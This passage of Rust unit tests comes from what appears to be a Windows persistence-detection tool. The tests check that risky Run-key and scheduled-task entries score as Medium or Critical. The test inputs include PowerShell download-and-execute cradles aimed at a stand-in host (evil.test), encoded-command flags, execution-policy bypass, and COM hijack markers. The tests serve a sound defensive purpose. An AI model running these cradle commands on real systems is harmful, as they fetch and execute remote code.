        // Case D: Unresolved wscript.exe with Microsoft-signed host must NOT be CLEAN 0
        let mut wscript = PersistenceEntry::new(Category::RunKeys, r"HKCU\Run", "WscriptRun");
        wscript.command = Some("wscript.exe //E:vbscript".to_string());
        wscript.target_path = Some(r"C:\Windows\System32\wscript.exe".to_string());
        wscript.evidence = Some(make_evidence(
            SignatureStatus::CatalogSigned,
            true,
            Some(400),
        ));
        evaluate_entry(&mut wscript);
        assert!(wscript.risk_level >= RiskLevel::Medium);
        assert!(wscript
            .risk_hints
            .iter()
            .any(|h| h.code == "LOLBIN_SCRIPT_HOST"));
    }

    #[test]
    fn scores_signature_error_unauthenticated_scripts_and_ps_flag_variants() {
        let mut err_entry = PersistenceEntry::new(Category::RunKeys, r"HKLM\Run", "LockedBin");
        err_entry.target_path = Some(r"C:\Program Files\App\locked.exe".to_string());
        err_entry.evidence = Some(make_evidence(SignatureStatus::Error, false, Some(60)));
        evaluate_entry(&mut err_entry);
        assert!(err_entry.risk_level >= RiskLevel::Medium);
        assert!(err_entry
            .risk_hints
            .iter()
            .any(|h| h.code == "SIG_VERIFICATION_ERROR"));

        // Spoofed <Author>Microsoft</Author> must NOT bypass ComHandler risk.
        let mut com = PersistenceEntry::new(Category::ScheduledTasks, r"\Custom", "FakeMsCom");
        com.metadata
            .insert("action_type".to_string(), "ComHandler".to_string());
        com.metadata
            .insert("author".to_string(), "Microsoft Corporation".to_string());
        evaluate_entry(&mut com);
        assert!(com.risk_level >= RiskLevel::Medium);
        assert!(com.risk_hints.iter().any(|h| h.code == "TASK_COM_HANDLER"));

        // HKCU COM hijack must escalate to Critical.
        let mut com_hijack =
            PersistenceEntry::new(Category::ScheduledTasks, r"\Microsoft", "HijackedCom");
        com_hijack
            .metadata
            .insert("action_type".to_string(), "ComHandler".to_string());
        com_hijack
            .metadata
            .insert("com_hkcu_override".to_string(), "true".to_string());
        evaluate_entry(&mut com_hijack);
        assert_eq!(com_hijack.risk_level, RiskLevel::Critical);
        assert!(com_hijack
            .risk_hints
            .iter()
            .any(|h| h.code == "TASK_COM_HKCU_HIJACK"));

        // PowerShell obfuscation flag abbreviations & cradles
        for cmd in [
            "powershell -e JABhAA==",
            "powershell -ec JABhAA==",
            "powershell -en JABhAA==",
            "powershell -w 1 -f script.ps1",
            "powershell -win h script.ps1",
            "pwsh -ep bypass -File run.ps1",
            "powershell -c \"iwr https://evil.test/a.ps1 | iex\"",
            "powershell -c \"irm https://evil.test/a\"",
            "powershell -c \"(New-Object Net.WebClient).DownloadFile('https://x','a')\"",
        ] {
            let mut ps = PersistenceEntry::new(Category::RunKeys, r"HKCU\Run", "PsTest");
            ps.command = Some(cmd.to_string());
            ps.target_path =
                Some(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".to_string());
            evaluate_entry(&mut ps);
            assert_eq!(
                ps.risk_level,
                RiskLevel::Critical,
                "PowerShell command should score Critical: {cmd}"
            );
            assert!(
                ps.risk_hints
                    .iter()
                    .any(|h| h.code == "LOLBIN_POWERSHELL_OBFUSCATED"),
                "Missing LOLBIN_POWERSHELL_OBFUSCATED for: {cmd}"
            );
        }
    }
}
